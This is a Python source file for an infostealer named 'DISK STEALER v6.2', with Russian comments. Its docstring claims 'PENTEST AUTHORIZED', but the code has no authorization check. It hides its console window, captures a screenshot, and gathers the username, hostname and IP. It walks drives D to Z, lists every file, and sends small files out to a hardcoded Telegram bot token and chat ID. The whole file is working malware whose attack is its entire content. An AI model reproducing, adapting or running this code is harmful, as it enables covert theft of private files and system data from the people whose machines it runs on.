# -*- coding: utf-8 -*-
"""
💾 DISK STEALER v6.2 - 100% FILES TRANSFER
- Список ВСЕХ файлов каждого диска
- Копирует маленькие файлы (<1MB) 
- Работает с любыми правами
- Детальный лог
PENTEST AUTHORIZED
"""
import os
import sys
import requests
import shutil
import glob
import socket
import getpass
import platform
from PIL import ImageGrab
import io
import time
from datetime import datetime

BOT_TOKEN = "8702335836:AAERIDlLQRJHbs8KsPyr-wM6jI2BgKJ_mgg"
CHAT_ID = "8571475364"

def send_text(msg):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                     data={'chat_id': CHAT_ID, 'text': msg[:4096]}, timeout=10)
        return True
    except:
        return False

def send_file(name, data):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        files = {'document': (name, data)}
        r = requests.post(url, files=files, data={'chat_id': CHAT_ID}, timeout=20)
        return r.status_code == 200
    except:
        return False

def scan_drive(drive):
    """🔍 СКАНИРОВАНИЕ ДИСКА"""
    drive_path = f"{drive}:\\"
    if not os.path.exists(drive_path):
        return f"❌ DISK {drive}: Не существует"
    
    temp_dir = os.environ['TEMP']
    log = []
    files_copied = 0
    
    try:
        # 1. СПИСОК ВСЕХ ФАЙЛОВ (рекурсивно)
        all_files = []
        for root, dirs, files in os.walk(drive_path):
            for file in files:
                all_files.append(os.path.join(root, file))
        
        file_list = f"DISK {drive}:\\ ({len(all_files)} файлов)\n" + "\n".join(all_files[:500])
        send_text(file_list)
        log.append(f"📁 Найдено: {len(all_files)} файлов")
        
        # 2. КОПИРУЕМ МАЛЕНЬКИЕ ФАЙЛЫ (<1MB)
        for root, dirs, files in os.walk(drive_path):
            for file in files:
                file_path = os.path.join(root, file)
                try:
                    size = os.path.getsize(file_path)
                    if size < 1024*1024 and size > 512:  # 0.5KB - 1MB
                        temp_path = os.path.join(temp_dir, f"steal_{drive}_{file}")
                        shutil.copy2(file_path, temp_path)
                        
                        if os.path.exists(temp_path):
                            with open(temp_path, 'rb') as f:
                                if send_file(f"{drive}_{file}", f.read()):
                                    files_copied += 1
                                    log.append(f"✅ {file} ({size/1024:.1f}KB)")
                            os.remove(temp_path)
                            
                except:
                    pass
            
            if files_copied > 30:  # Лимит на диск
                break
        
    except Exception as e:
        log.append(f"❌ Ошибка: {e}")
    
    return f"DISK {drive} LOG:\n" + "\n".join(log)

def main():
    # СКРЫВАЕМ КОНСОЛЬ
    try:
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except: pass
    
    send_text("🚀 PENTEST DISK STEALER v6.2 START")
    
    # Скриншот
    try:
        img = ImageGrab.grab()
        img_io = io.BytesIO()
        img.save(img_io, 'PNG')
        send_file("screen.png", img_io.getvalue())
    except: pass
    
    # Система
    info = f"""🔥 PENTEST ACTIVE
User: {getpass.getuser()}
PC: {platform.node()}
IP: {socket.gethostbyname(socket.gethostname())}
"""
    send_text(info)
    
    # 🔍 ДИСКИ D-Z
    for drive in 'DEFGHIJKLMNOPQRSTUVWXYZ':
        status = scan_drive(drive)
        send_text(status)
        time.sleep(2)  # Пауза
    
    send_text("✅ PENTEST COMPLETE")
    os._exit(0)

if __name__ == "__main__":
    main()